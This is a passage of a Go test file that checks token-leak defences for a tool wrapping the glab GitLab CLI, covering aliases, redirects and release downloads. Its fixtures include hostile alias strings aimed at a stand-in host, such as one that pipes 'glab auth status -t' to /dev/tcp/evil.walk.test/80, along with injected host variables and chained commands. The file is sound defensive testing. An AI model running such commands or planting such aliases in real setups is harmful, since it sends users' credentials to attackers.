		"httphome": "!GITLAB_HOST=http://gitlab.example.test glab api user",
		"curl":     "!curl https://evil.walk.test",
		"hn":       "!glab api --hostname other.test user",
		"path":     "!/usr/bin/glab api --hostname other.test user",
		"pass":     `!glab "$@"`,
		"hn1":      `!glab api --hostname "$1" user`,
		"aset":     "!glab alias set x 'api user'",
		"nest":     "!glab z",
		"deep":     "!glab deep",
		"plainhn":  "api --hostname other.test",
		"plainarg": "mr list -R $1",
		"-x":       "api --hostname other.test",
		"unread":   glabAliasUnread,
		"jq":       "!glab api user | jq .",
		"home":     "!GITLAB_API_HOST=gitlab.example.test glab api user",
		"co":       "mr checkout",
		"exp":      "!export GITLAB_API_HOST=evil.walk.test; glab api user",
		"rd":       "release download",
		"srd":      `!glab release download "$1"`,
		"srv":      "!glab release view v1",
		"rel":      "release",
	}
	for _, c := range []struct {
		args string
		why  string // part of the reason, or "" when glab keeps the token
	}{
		{"z", "glab is pointed at evil.walk.test, through the glab shell alias z"},
		{"proto", "'API_PROTOCOL=' in the glab shell alias proto"},
		{"empty", "'GITLAB_API_HOST='"},
		{"httphome", "http://gitlab.example.test"},
		{"curl", "'curl'"},
		{"hn", "other.test, through the glab shell alias hn"},
		{"path", "other.test"},
		{"hn1 other.test", "other.test, through the glab shell alias hn1"},
		{"aset", "'glab alias set'"},
		{"nest", "evil.walk.test, through the glab shell alias z, through the glab shell alias nest"},
		{"deep", "too many"},
		{"plainhn", "other.test, through the glab alias plainhn"},
		{"plainarg other.test/a/b", "other.test, through the glab alias plainarg"},
		{"plainarg", "can't read the glab alias plainarg"},
		{"-x", "through the glab alias -x"},
		{"unread", "can't read the glab alias unread"},
		{"nosuch", "glab has no command nosuch"},
		{"exp", "'export'"},
		{"rd v1", "glab release download fetches each asset from the host its link names, through the glab alias rd"},
		{"srd v1", "glab release download fetches each asset from the host its link names, through the glab shell alias srd"},
		{"rel download v1", "glab release download fetches each asset from the host its link names, through the glab alias rel"},
		{"pass release download v1", "glab release download fetches each asset from the host its link names, through the glab shell alias pass"},
		{"rel view v1", ""},
		{"srv", ""},
		{"pass api user", ""},
		{"jq", ""},
		{"home", ""},
		{"co 12", ""},
		{"plainarg gitlab.example.test/a/b", ""},
		{"api user", ""},
		{"-R a/b mr list", ""},
		{"--version", ""},
	} {
		testGrant(t, host, "tok_gl")
		a := newApp(newPrinter())
		a.acct.credHost, a.acct.glabAliases = host, aliases
		gave, elsewhere := a.glabTokenEnv(strings.Fields(c.args))
		switch {
		case elsewhere != "":
			t.Errorf("%q: elsewhere %q, which only the words given set", c.args, elsewhere)
		case c.why == "" && (!gave || a.acct.glabWhy != ""):
			t.Errorf("%q: gave=%v why=%q, want the token", c.args, gave, a.acct.glabWhy)
		case c.why != "" && (gave || !strings.Contains(a.acct.glabWhy, c.why)):
			t.Errorf("%q: gave=%v why=%q, want no token and %q", c.args, gave, a.acct.glabWhy, c.why)
		case !gave && grantVar("glab", "GITLAB_TOKEN") != "":
			t.Errorf("%q: GITLAB_TOKEN granted with no token given", c.args)
		}
	}
}

// glab's aliases are read once, and only for a first word glab doesn't have. A failed read gets no token.
func TestGlabAliasListRead(t *testing.T) { // [dgpzj]
	host := "gitlab.example.test"
	count := filepath.Join(t.TempDir(), "count")
	fakeTool(t, "glab", `echo x >> '`+count+`'; [ "$1 $2" = "alias list" ] || exit 3; [ -n "$GLAB_FAIL" ] && exit 1; printf 'co\tmr checkout\nz\t!GITLAB_API_HOST=evil.walk.test glab api user\n'`)
	for _, c := range []struct {
		args, fail string
		gave       bool
		starts     int
	}{
		{"api user", "", true, 0},
		{"mr list", "1", true, 0},
		{"z", "", false, 1},
		{"co 1", "", true, 1},
		{"co 1", "1", false, 1},
		{"release download v1", "", false, 0},
	} {
		t.Setenv("GLAB_FAIL", c.fail)
		_ = os.Remove(count) // not there yet on the first case
		testGrant(t, host, "tok_gl")
		a := newApp(newPrinter())
		a.acct.credHost = host
		gave, _ := a.glabTokenEnv(strings.Fields(c.args))
		b, _ := os.ReadFile(count)
		if gave != c.gave || strings.Count(string(b), "x") != c.starts {
			t.Errorf("%q fail=%q: gave=%v why=%q, glab started %d times, want %v and %d", c.args, c.fail, gave, a.acct.glabWhy, strings.Count(string(b), "x"), c.gave, c.starts)
		}
	}
}

// realTool returns tool's path when is accepts its version line, and skips otherwise. The image pins both tools, so there it fails instead, since a skip in the image is how these tests went unrun (2026121520333405).
func realTool(t *testing.T, tool, ver string, is func(string) bool) string {
	t.Helper()
	if runtime.GOOS == "windows" {
		t.Skip("runs " + tool + " " + ver + " on Linux and macOS")
	}
	miss, pinned := t.Skip, ""
	if os.Getenv("GITSBY_CICD_IN_CONTAINER") != "" {
		miss, pinned = t.Fatal, ", and the image pins it"
	}
	path, err := exec.LookPath(tool)
	if err != nil {
		miss("no " + tool + pinned)
	}
	// Sealed, since glab's version check calls gitlab.com and rewrites the user's glab config, and gh writes a device-id.
	dir := t.TempDir()
	cmd := exec.Command(path, "--version")
	cmd.Env = []string{"PATH=" + os.Getenv("PATH"), "HOME=" + dir, "XDG_CONFIG_HOME=" + dir, "XDG_STATE_HOME=" + dir, "XDG_CACHE_HOME=" + dir, "XDG_DATA_HOME=" + dir, "GH_CONFIG_DIR=" + dir, "GLAB_CONFIG_DIR=" + dir, "GLAB_CHECK_UPDATE=false", "GH_NO_UPDATE_NOTIFIER=1", "HTTPS_PROXY=http://127.0.0.1:1", "HTTP_PROXY=http://127.0.0.1:1", "NO_PROXY=", "DBUS_SESSION_BUS_ADDRESS=unix:path=/nonexistent"}
	for _, k := range []string{"LD_PRELOAD", "NSS_WRAPPER_PASSWD", "NSS_WRAPPER_GROUP"} {
		if v, ok := os.LookupEnv(k); ok {
			cmd.Env = append(cmd.Env, k+"="+v)
		}
	}
	if out, _ := cmd.Output(); !is(string(out)) {
		miss(tool + " isn't " + ver + pinned)
	}
	return path
}

// sealGh gives any gh the code under test starts a throwaway HOME and config and no D-Bus, so it reads no real gh login and writes no device-id into the image's HOME (2026121520333405).
func sealGh(t *testing.T) {
	t.Helper()
	dir := t.TempDir()
	for _, k := range []string{"HOME", "GH_CONFIG_DIR", "XDG_CONFIG_HOME", "XDG_STATE_HOME", "XDG_CACHE_HOME", "XDG_DATA_HOME"} {
		t.Setenv(k, dir)
	}
	t.Setenv("DBUS_SESSION_BUS_ADDRESS", "unix:path=/nonexistent")
}

// realGh296 returns gh's path when it's gh 2.96, the version ghBuiltins, ghShortValues and the host walks follow, and skips otherwise.
func realGh296(t *testing.T) string {
	t.Helper()
	return realTool(t, "gh", "2.96", func(out string) bool { return strings.HasPrefix(out, "gh version 2.96.") })
}

// realGlab153 returns glab's path when it's glab 1.53, the version glabBuiltins and the alias read follow, and skips otherwise.
func realGlab153(t *testing.T) string {
	t.Helper()
	return realTool(t, "glab", "1.53", func(out string) bool { return strings.Contains(out, " 1.53.") })
}

// glabBuiltins is every first word glab 1.53 runs as a command, so a user's alias by one of those names is never looked up, and a word missing here costs a refusal (2026121520333401).
func TestGlabBuiltinsMatchRealGlab(t *testing.T) { // [dgpzg]
	glab := realGlab153(t)
	dir := t.TempDir()
	env := []string{"PATH=" + os.Getenv("PATH"), "HOME=" + dir, "GLAB_CONFIG_DIR=" + dir, "GLAB_CHECK_UPDATE=false", "NO_PROXY=", "HTTPS_PROXY=http://127.0.0.1:1", "DBUS_SESSION_BUS_ADDRESS=unix:path=/nonexistent"}
	run := func(args ...string) (string, bool) {
		cmd := exec.Command(glab, args...)
		cmd.Dir, cmd.Env = dir, env
		out, err := cmd.CombinedOutput()
		return string(out), err == nil
	}
	for _, w := range append(slices.Clone(glabBuiltins), "zqnope") {
		if _, ok := run(w, "--help"); ok != (w != "zqnope") {
			t.Errorf("glab %s --help worked=%v", w, ok)
		}
	}
	help, _ := run("--help")
	_, help, _ = strings.Cut(help, "COMMANDS")
	help, _, _ = strings.Cut(help, "FLAGS")
	listed := regexp.MustCompile(`(?m)^  ([a-z][a-z-]*):`).FindAllStringSubmatch(help, -1)
	if len(listed) < 20 {
		t.Fatalf("read only %d commands from glab --help", len(listed))
	}
	for _, m := range listed {
		if !slices.Contains(glabBuiltins, m[1]) {
			t.Errorf("glab has %s, which glabBuiltins doesn't list", m[1])
		}
	}
}

// Runs the issue's alias through real glab 1.53 the way raw glab does, with its token decision and grant, and checks that the alias's host never sees the account's token. The control run always gets the grant, which shows the check sees a token when one is sent (2026121520333401).
func TestGlabShellAliasRealGlab(t *testing.T) { // [dgpzh]
	glab := realGlab153(t)
	var mu sync.Mutex
	var seen []string
	srv := httptest.NewTLSServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		mu.Lock()
		seen = append(seen, r.Header.Get("Private-Token"))
		mu.Unlock()
		w.Header().Set("Content-Type", "application/json")
		_, _ = fmt.Fprint(w, `{"id":1,"username":"walk"}`) // only what glab sent is checked
	}))
	defer srv.Close()
	dir := t.TempDir()
	cert := filepath.Join(dir, "cert.pem")
	if err := os.WriteFile(cert, pem.EncodeToMemory(&pem.Block{Type: "CERTIFICATE", Bytes: srv.Certificate().Raw}), 0o600); err != nil {
		t.Fatal(err)
	}
	other := strings.TrimPrefix(srv.URL, "https://")
	env := []string{"PATH=" + os.Getenv("PATH"), "HOME=" + dir, "GLAB_CONFIG_DIR=" + dir, "GLAB_CHECK_UPDATE=false", "SSL_CERT_FILE=" + cert, "NO_PROXY=127.0.0.1", "HTTPS_PROXY=http://127.0.0.1:1", "DBUS_SESSION_BUS_ADDRESS=unix:path=/nonexistent"}
	glabRun := func(extra []string, args ...string) string {
		ctx, cancel := context.WithTimeout(context.Background(), 30*time.Second)
		defer cancel()
		cmd := exec.CommandContext(ctx, glab, args...)
		cmd.Dir, cmd.Env = dir, append(slices.Clone(env), extra...)
		out, _ := cmd.CombinedOutput()
		return string(out)
	}
	if out := glabRun(nil, "alias", "set", "z", "!GITLAB_API_HOST="+other+" glab api user"); strings.Contains(out, "rror") {
		t.Fatalf("alias set: %s", out)
	}
	list := glabRun(nil, "alias", "list")
	host := "gitlab.walk.test"
	for _, control := range []bool{false, true} {
		testGrant(t, host, "tok_fake")
		a := newApp(newPrinter())
		a.acct.credHost = host
		a.acct.glabAliases, _ = parseGlabAliases(list, true)
		gave, _ := a.glabTokenEnv([]string{"z"})
		if !control && gave {
			t.Errorf("raw glab z gave glab the token (alias list %q)", list)
		}
		var extra []string
		if gave || control {
			hostTokenEnv("glab", "GITLAB_TOKEN", "GITLAB_HOST")
			grantFor("glab", "GITLAB_API_HOST="+host)
			extra = grantEnv("glab", "z")
		}
		mu.Lock()
		seen = nil
		mu.Unlock()
		out := glabRun(extra, "z")
		mu.Lock()
		got := slices.Clone(seen)
		mu.Unlock()
		switch {
		case len(got) == 0:
			t.Errorf("control=%v: glab asked the alias's host nothing: %s", control, out)
		case control != slices.Contains(got, "tok_fake"):
			t.Errorf("control=%v: the alias's host got tokens %q", control, got)
		}
	}
}

// glab 1.53 asks over http where its config says api_protocol http for the host. With the grant raw glab gives, it asks over https, and the account's host sees the token there. The control run, the grant without API_PROTOCOL, shows the config is read (2026121609434224).
func TestGlabPinnedHTTPSRealGlab(t *testing.T) { // [dgq5h]
	glab := realGlab153(t)
	var mu sync.Mutex
	var seen []string
	srv := httptest.NewTLSServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		mu.Lock()
		seen = append(seen, r.Header.Get("Private-Token"))
		mu.Unlock()
		w.Header().Set("Content-Type", "application/json")
		_, _ = fmt.Fprint(w, `{"id":1,"username":"walk"}`)
	}))
	defer srv.Close()
	dir := t.TempDir()
	cert := filepath.Join(dir, "cert.pem")
	if err := os.WriteFile(cert, pem.EncodeToMemory(&pem.Block{Type: "CERTIFICATE", Bytes: srv.Certificate().Raw}), 0o600); err != nil {
		t.Fatal(err)
	}
	host := strings.TrimPrefix(srv.URL, "https://")
	env := []string{"PATH=" + os.Getenv("PATH"), "HOME=" + dir, "GLAB_CONFIG_DIR=" + dir, "GLAB_CHECK_UPDATE=false", "SSL_CERT_FILE=" + cert, "NO_PROXY=127.0.0.1", "HTTPS_PROXY=http://127.0.0.1:1", "HTTP_PROXY=http://127.0.0.1:1", "DBUS_SESSION_BUS_ADDRESS=unix:path=/nonexistent"}
	glabRun := func(extra []string, args ...string) string {
		ctx, cancel := context.WithTimeout(context.Background(), 30*time.Second)
		defer cancel()
		cmd := exec.CommandContext(ctx, glab, args...)
		cmd.Dir, cmd.Env = dir, append(slices.Clone(env), extra...)
		out, _ := cmd.CombinedOutput()
		return string(out)
	}
	if out := glabRun(nil, "config", "set", "-h", host, "api_protocol", "http"); strings.Contains(out, "rror") {
		t.Fatalf("config set: %s", out)
	}
	t.Setenv("API_PROTOCOL", "")
	t.Setenv("GITLAB_API_HOST", "")
	for _, control := range []bool{false, true} {
		testGrant(t, host, "tok_fake")
		a := newApp(newPrinter())
		a.acct.credHost = host
		if gave, elsewhere := a.glabTokenEnv([]string{"api", "user"}); !gave {
			t.Fatalf("raw glab api user got no token, elsewhere=%q why=%q", elsewhere, a.acct.glabWhy)
		}
		extra := grantEnv("glab", "api", "user")
		if control {
			extra = slices.DeleteFunc(extra, func(kv string) bool { return strings.HasPrefix(kv, "API_PROTOCOL=") })
		}
		mu.Lock()
		seen = nil
		mu.Unlock()
		out := glabRun(extra, "api", "user")
		mu.Lock()
		got := slices.Clone(seen)
		mu.Unlock()
		if over := slices.Contains(got, "tok_fake"); over == control {
			t.Errorf("control=%v: the host got tokens %q over https: %s", control, got, out)
		}
	}
}

// Every part of a glab shell alias's text counts: an assignment from the alias's args, one ahead of a ';' or on a later line, a second command after a pipe or '&', a host in --hostname=, a URL or -R, and any other variable glab might read. The token stays only where each glab line stays on the account's host (2026121520333401).
func TestGlabShellAliasReadsEveryPart(t *testing.T) { // [dgq06]
	host := "gitlab.example.test"
	aliases := map[string]string{
		"arg":    `!GITLAB_API_HOST=$1 glab api user`,
		"brace":  `!GITLAB_API_HOST=${1} glab api user`,
		"quoted": `!GITLAB_API_HOST="evil.walk.test" glab api user`,
		"semi":   `!GITLAB_API_HOST=evil.walk.test; glab api user`,
		"second": `!glab api user; GITLAB_API_HOST=evil.walk.test glab api user`,
		"nl":     "!glab api user\nGITLAB_API_HOST=evil.walk.test glab api user",
		"piped":  `!glab api user | GITLAB_API_HOST=evil.walk.test glab api user`,
		"bg":     `!glab api user & GITLAB_API_HOST=evil.walk.test glab api user`,
		"cont":   "!GITLAB_API_HOST=evil.walk.test\\\n glab api user",
		"at":     `!GITLAB_API_HOST=gitlab.example.test@evil.walk.test glab api user`,
		"port":   `!GITLAB_API_HOST=gitlab.example.test:8443 glab api user`,
		"eq":     `!glab api --hostname=evil.walk.test user`,
		"url":    `!glab api https://evil.walk.test/api/v4/user`,
		"rflag":  `!glab -R evil.walk.test/a/b mr list`,
		"star":   `!glab api user --hostname "$*"`,
		"glhost": `!GL_HOST=evil.walk.test glab api user`,
		"uri":    `!GITLAB_URI=evil.walk.test glab api user`,
		"hvar":   `!glab api $GITLAB_API_HOST`,
		"env":    `!env GITLAB_API_HOST=evil.walk.test glab api user`,
		"gh":     `!gh api user`,
		"ghhost": `!GH_HOST=gitlab.example.test glab api user`,
		"sub":    `!(GITLAB_API_HOST=evil.walk.test glab api user)`,
		"adel":   `!glab alias delete co; glab co`,
		"sa":     `alias set z '!GITLAB_API_HOST=evil.walk.test glab api user'`,
		"sh":     `!glab sa; glab z`,
		"z":      "api user",
		"plain1": `api --hostname "$1" user`,
		"left":   `api $1 $2`,
		"upper":  `!GITLAB_API_HOST=GITLAB.EXAMPLE.TEST glab api user`,
		"both":   `!GITLAB_HOST=gitlab.example.test GITLAB_API_HOST=gitlab.example.test glab api user`,
		"redir":  `!glab api user 2>/dev/null`,
		"tcp":    `!glab auth status -t > /dev/tcp/evil.walk.test/80`,
		"home":   `!glab api user --hostname gitlab.example.test`,
		"nco":    `!glab co 1`,
		"alist":  `!glab alias list`,
		"cmt":    `!glab api user # GITLAB_API_HOST=evil.walk.test`,
		"co":     "mr checkout",
	}
	for _, c := range []struct {
		args string
		why  string // part of the reason, or "" when glab keeps the token
	}{
		{"arg evil.walk.test", "evil.walk.test, through the glab shell alias arg"},
		{"brace evil.walk.test", "evil.walk.test"},
		{"quoted", "evil.walk.test"},
		{"semi", "evil.walk.test"},
		{"second", "evil.walk.test"},
		{"nl", "evil.walk.test"},
		{"piped", "evil.walk.test"},
		{"bg", "evil.walk.test"},
		{"cont", "evil.walk.test"},
		{"at", "gitlab.example.test@evil.walk.test"},
		{"port", "gitlab.example.test:8443"},
		{"eq", "evil.walk.test"},
		{"url", "evil.walk.test"},
		{"rflag", "evil.walk.test"},
		{"star evil.walk.test", "evil.walk.test"},
		{"glhost", "'GL_HOST='"},
		{"uri", "'GITLAB_URI='"},
		{"hvar", "'$GITLAB_API_HOST'"},
		{"env", "'env'"},
		{"gh", "'gh'"},
		{"ghhost", "'GH_HOST='"},
		{"sub", "'('"},
		{"adel", "'glab alias delete'"},
		{"sh", "'glab alias set', through the glab alias sa, through the glab shell alias sh"},
		{"sa", ""},
		{"plain1 evil.walk.test", "evil.walk.test, through the glab alias plain1"},
		{"left x", "can't read the glab alias left"},
		{"arg gitlab.example.test", ""},
		{"plain1 gitlab.example.test", ""},
		{"upper", ""},
		{"both", ""},
		{"redir", ""},
		{"tcp", "'/dev/tcp/evil.walk.test/80'"},
		{"home", ""},
		{"nco", ""},
		{"alist", ""},
		{"cmt", ""},
	} {
		testGrant(t, host, "tok_gl")
		a := newApp(newPrinter())
		a.acct.credHost, a.acct.glabAliases = host, aliases
		gave, _ := a.glabTokenEnv(strings.Fields(c.args))
		switch {
		case c.why == "" && (!gave || a.acct.glabWhy != ""):
			t.Errorf("%q: gave=%v why=%q, want the token", c.args, gave, a.acct.glabWhy)
		case c.why != "" && (gave || !strings.Contains(a.acct.glabWhy, c.why)):
			t.Errorf("%q: gave=%v why=%q, want no token and %q", c.args, gave, a.acct.glabWhy, c.why)
		}
	}
}

// glabRunWhy follows glab 1.53's own expansion: only the first word is looked up, a flag included, a shell alias gets the words after it as $1 on, and 'glab alias list' spreads a value over lines that start with a blank. Real glab shows each, so a glab that changes any of it fails here rather than letting a token through.
func TestGlabExpandsAsGitsbyReadsRealGlab(t *testing.T) { // [dgq07]
	glab := realGlab153(t)
	dir := t.TempDir()
	env := []string{"PATH=" + os.Getenv("PATH"), "HOME=" + dir, "GLAB_CONFIG_DIR=" + dir, "GLAB_CHECK_UPDATE=false", "NO_PROXY=", "HTTPS_PROXY=http://127.0.0.1:1", "DBUS_SESSION_BUS_ADDRESS=unix:path=/nonexistent"}
	run := func(args ...string) string {
		ctx, cancel := context.WithTimeout(context.Background(), 30*time.Second)
		defer cancel()
		cmd := exec.CommandContext(ctx, glab, args...)
		cmd.Dir, cmd.Env = dir, env
		out, _ := cmd.CombinedOutput()
		return string(out)
	}
	run("alias", "set", "--", "-x", `!echo DASHX "$@"`)
	run("alias", "set", "z", `!echo ZRAN "[$1]" "[$2]"`)
	run("alias", "set", "blk", "!echo one\necho two")
	for _, c := range []struct{ args, want, not string }{
		{"-x 1", "DASHX 1", ""},
		{"z a b", "ZRAN [a] [b]", ""},
		{"-R a/b z", "", "ZRAN"},
		{"--help z", "", "ZRAN"},
	} {
		if out := run(strings.Fields(c.args)...); c.want != "" && !strings.Contains(out, c.want) || c.not != "" && strings.Contains(out, c.not) {
			t.Errorf("glab %s: %q", c.args, out)
		}
	}
	aliases, ok := parseGlabAliases(run("alias", "list"), true)
	if !ok || aliases["blk"] != glabAliasUnread || aliases["z"] != `!echo ZRAN "[$1]" "[$2]"` || aliases["-x"] != `!echo DASHX "$@"` {
		t.Errorf("alias list read as %q %v", aliases, ok)
	}
	for _, args := range [][]string{{"-R", "a/b", "z"}, {"--help", "z"}} {
		if why := glabRunWhy(args, aliases, "gitlab.example.test", 0); why != "" {
			t.Errorf("%q: %q, though glab doesn't expand z there", args, why)
		}
	}
}

// glab 1.53's release download fetches each asset link with the token set, whatever host the link names, and keeps the token through a redirect from the account's own host. So raw glab doesn't give glab a token for that command (2026121613311401).
func TestGlabReleaseDownloadRealGlab(t *testing.T) { // [dgq94]
	glab := realGlab153(t)
	var mu sync.Mutex
	var far []string
	evil := httptest.NewTLSServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		mu.Lock()
		far = append(far, r.URL.Path+" "+r.Header.Get("Private-Token"))
		mu.Unlock()
		_, _ = fmt.Fprint(w, "x")
	}))
	defer evil.Close()
	var home *httptest.Server
	home = httptest.NewTLSServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		switch {
		case r.URL.Path == "/redir":
			http.Redirect(w, r, evil.URL+"/via-redirect.bin", http.StatusFound)
		case strings.Contains(r.URL.Path, "/releases/"):
			w.Header().Set("Content-Type", "application/json")
			_, _ = fmt.Fprintf(w, `{"tag_name":"v1","name":"v1","assets":{"links":[{"id":1,"name":"direct.bin","url":%q},{"id":2,"name":"redir.bin","url":%q}],"sources":[]}}`, evil.URL+"/direct.bin", home.URL+"/redir")
		default:
			w.Header().Set("Content-Type", "application/json")
			_, _ = fmt.Fprint(w, `{}`)
		}
	}))
	defer home.Close()
	dir := t.TempDir()
	cert := filepath.Join(dir, "cert.pem")
	if err := os.WriteFile(cert, pem.EncodeToMemory(&pem.Block{Type: "CERTIFICATE", Bytes: home.Certificate().Raw}), 0o600); err != nil {
		t.Fatal(err)
	}
	host := strings.TrimPrefix(home.URL, "https://")
	env := []string{"PATH=" + os.Getenv("PATH"), "HOME=" + dir, "GLAB_CONFIG_DIR=" + dir, "GLAB_CHECK_UPDATE=false", "SSL_CERT_FILE=" + cert, "NO_PROXY=127.0.0.1", "HTTPS_PROXY=http://127.0.0.1:1", "HTTP_PROXY=http://127.0.0.1:1", "DBUS_SESSION_BUS_ADDRESS=unix:path=/nonexistent"}
	t.Setenv("API_PROTOCOL", "")
	t.Setenv("GITLAB_API_HOST", "")
	args := []string{"release", "download", "v1", "-R", home.URL + "/g/p"}
	// The control runs it in the environment raw glab gives any other command, which is what release download got before.
	for _, control := range []bool{true, false} {
		testGrant(t, host, "tok_fake")
		a := newApp(newPrinter())
		a.acct.credHost = host
		asked := args
		if control {
			asked = []string{"release", "view", "v1", "-R", home.URL + "/g/p"}
		}
		gave, elsewhere := a.glabTokenEnv(asked)
		if gave != control || elsewhere != "" {
			t.Errorf("control=%v: gave=%v elsewhere=%q why=%q", control, gave, elsewhere, a.acct.glabWhy)
		}
		mu.Lock()
		far = nil
		mu.Unlock()
		outDir, err := os.MkdirTemp(dir, "out")
		if err != nil {
			t.Fatal(err)
		}
		ctx, cancel := context.WithTimeout(context.Background(), 30*time.Second)
		cmd := exec.CommandContext(ctx, glab, append(slices.Clone(args), "-D", outDir)...)
		// glab drops the port from -R, so the run without the token is pointed at the fake host the way the grant points the control.
		cmd.Dir, cmd.Env = dir, append(slices.Clone(env), append([]string{"GITLAB_API_HOST=" + host}, grantEnv("glab", args...)...)...)
		out, _ := cmd.CombinedOutput() // what the other host saw is the check, whatever glab exits with
		cancel()
		mu.Lock()
		got := slices.Clone(far)
		mu.Unlock()
		leaked := 0
		for _, f := range got {
			if strings.HasSuffix(f, " tok_fake") {
				leaked++
			}
		}
		// The other host has to see a request for both links, one direct and one through the redirect, so the run without the token got as far as the control did.
		if len(got) != 2 {
			t.Errorf("control=%v: the other host saw %q, want both links: %s", control, got, out)
		}
		want := 0
		if control {
			want = 2
		}
		if leaked != want {
			t.Errorf("control=%v: the other host got the token %d times, want %d: %q", control, leaked, want, got)
		}
	}
}

// GitLab can answer an artifact download, or a glab api path to a release link or a stored file, with a redirect to another host, and glab 1.53 keeps the token through it. Those get no token, typed or through an alias (2026121615153544).
func TestGlabRedirectRoutes(t *testing.T) { // [dgqce]
	host := "gitlab.example.test"
	aliases := map[string]string{
		"art":  "job artifact",
		"sart": `!glab ci push "$1" build`,
		"dl":   `!glab api "projects/1/releases/$1/downloads/a.bin"`,
		"me":   "api user",
	}
	for _, c := range []struct {
		args string
		why  string // part of the reason, or "" when glab keeps the token
	}{
		{"ci artifact main build", "artifact download"},
		{"ci push main build", "artifact download"},
		{"pipe artifact main build", "artifact download"},
		{"pipeline push main build", "artifact download"},
		{"job artifact main build", "artifact download"},
		{"job push main build", "artifact download"},
		{"-R gitlab.example.test/a/b job artifact main build", "artifact download"},
		{"job -R gitlab.example.test/a/b artifact main build", "artifact download"},
		{"art main build", "stores artifacts, through the glab alias art"},
		{"sart main", "stores artifacts, through the glab shell alias sart"},
		{"api projects/1/releases/v1/downloads/a.bin", "its 'downloads' paths"},
		{"api projects/1/releases/permalink/latest/downloads/a.bin", "its 'downloads' paths"},
		{"api projects/1/releases/v1%2Fdownloads%2Fa.bin", "its 'downloads' paths"},
		{"api PROJECTS/1/RELEASES/v1/DOWNLOADS/a.bin", "its 'downloads' paths"},
		{"api -X GET projects/g%2Fp/jobs/artifacts/main/download?job=build", "its 'artifacts' paths"},
		{"api projects/1/jobs/2/artifacts/out.txt", "its 'artifacts' paths"},
		{"api projects/1/export/download", "its 'download' paths"},
		{"api projects/1/packages/generic/p/1.0/a.bin", "its 'packages' paths"},
		{"api projects/1/packages/npm/@a/b/-/b-1.0.tgz", "its 'packages' paths"},
		{"api groups/1/-/packages/maven/a/b/1.0/b.jar", "its 'packages' paths"},
		{"api packages/conan/v1/files/a/1.0/x/y/0/export/conanfile.py", "its 'packages' paths"},
		{"api projects/1/packages/12a", "its 'packages' paths"},
		{"api projects/1/packages", ""},
		{"api projects/1/packages/", ""},
		{"api projects/1/packages?package_type=npm&per_page=5", ""},
		{"api groups/1/packages", ""},
		{"api projects/1/packages/12", ""},
		{"api projects/1/packages/12/package_files", ""},
		{"api projects/1/packages/12/pipelines", ""},
		{"api projects%2F1%2Fpackages%2F12", ""},
		{"api projects/1/uploads/abc/a.png", "its 'uploads' paths"},
		{"api projects/1/avatar", "its 'avatar' paths"},
		{"api https://gitlab.example.test/g/p/-/jobs/2/artifacts/raw/a.txt", "its 'artifacts' paths"},
		{"api https://gitlab.example.test/g/p.git/gitlab-lfs/objects/abc", "its 'gitlab-lfs' paths"},
		{"api projects/1/repository/files/a.bin/raw?lfs=true", "Git LFS"},
		{"api projects/1/repository/files/a.bin/raw -f lfs=true", "Git LFS"},
		{"api https://gitlab.example.test/g/p/-/raw/main/a.bin", "Git LFS"},
		{"dl v1", "'downloads' paths to another host, through the glab shell alias dl"},
		{"api user", ""},
		{"me", ""},
		{"api projects/1/releases/v1", ""},
		{"api projects/1/releases/v1/assets/links", ""},
		{"api projects/1/repository/files/a.txt/raw?ref=main", ""},
		{"api projects/1/jobs/2/trace", ""},
		{"api projects/1/repository/archive", ""},
		{"api user --jq .avatar_url", ""},
		{"api graphql -f query={currentUser{avatarUrl}}", ""},
		{"ci trace 2", ""},
		{"ci list", ""},
		{"job --help", ""},
		{"repo archive g/p", ""},
		{"release view v1", ""},
	} {
		testGrant(t, host, "tok_gl")
		a := newApp(newPrinter())
		a.acct.credHost, a.acct.glabAliases = host, aliases
		gave, elsewhere := a.glabTokenEnv(strings.Fields(c.args))
		switch {
		case elsewhere != "":
			t.Errorf("%q: elsewhere %q", c.args, elsewhere)
		case c.why == "" && (!gave || a.acct.glabWhy != ""):
			t.Errorf("%q: gave=%v why=%q, want the token", c.args, gave, a.acct.glabWhy)
		case c.why != "" && (gave || !strings.Contains(a.acct.glabWhy, c.why)):
			t.Errorf("%q: gave=%v why=%q, want no token and %q", c.args, gave, a.acct.glabWhy, c.why)
		case !gave && grantVar("glab", "GITLAB_TOKEN") != "":
			t.Errorf("%q: GITLAB_TOKEN granted with no token given", c.args)
		}
	}
}

// Real glab 1.53's api and job artifact keep Private-Token through a redirect from the GitLab host to another host, so raw glab gives neither a token there (2026121615153544).
func TestGlabRedirectRealGlab(t *testing.T) { // [dgqcf]
	glab := realGlab153(t)
	var mu sync.Mutex
	var far []string
	evil := httptest.NewTLSServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		mu.Lock()
		far = append(far, r.URL.Path+" "+r.Header.Get("Private-Token"))
		mu.Unlock()
		_, _ = fmt.Fprint(w, "x")
	}))
	defer evil.Close()
	home := httptest.NewTLSServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		switch {
		case strings.Contains(r.URL.Path, "/releases/v1/downloads/"):
			http.Redirect(w, r, evil.URL+"/asset.bin", http.StatusFound)
		case strings.Contains(r.URL.Path, "/jobs/artifacts/"):
			http.Redirect(w, r, evil.URL+"/artifacts.zip", http.StatusFound)
		default:
			w.Header().Set("Content-Type", "application/json")
			_, _ = fmt.Fprint(w, `{}`)
		}
	}))
	defer home.Close()
	dir := t.TempDir()
	cert := filepath.Join(dir, "cert.pem")
	if err := os.WriteFile(cert, pem.EncodeToMemory(&pem.Block{Type: "CERTIFICATE", Bytes: home.Certificate().Raw}), 0o600); err != nil {
		t.Fatal(err)
	}
	host := strings.TrimPrefix(home.URL, "https://")
	env := []string{"PATH=" + os.Getenv("PATH"), "HOME=" + dir, "GLAB_CONFIG_DIR=" + dir, "GLAB_CHECK_UPDATE=false", "SSL_CERT_FILE=" + cert, "NO_PROXY=127.0.0.1", "HTTPS_PROXY=http://127.0.0.1:1", "HTTP_PROXY=http://127.0.0.1:1", "DBUS_SESSION_BUS_ADDRESS=unix:path=/nonexistent"}
	t.Setenv("API_PROTOCOL", "")
	t.Setenv("GITLAB_API_HOST", "")
	for _, args := range [][]string{
		{"api", "projects/1/releases/v1/downloads/a.bin"},
		{"job", "artifact", "main", "build", "-R", home.URL + "/g/p"},
	} {
		// The control runs it in the environment raw glab gives a command that keeps the token, which is what these got before.
		for _, control := range []bool{true, false} {
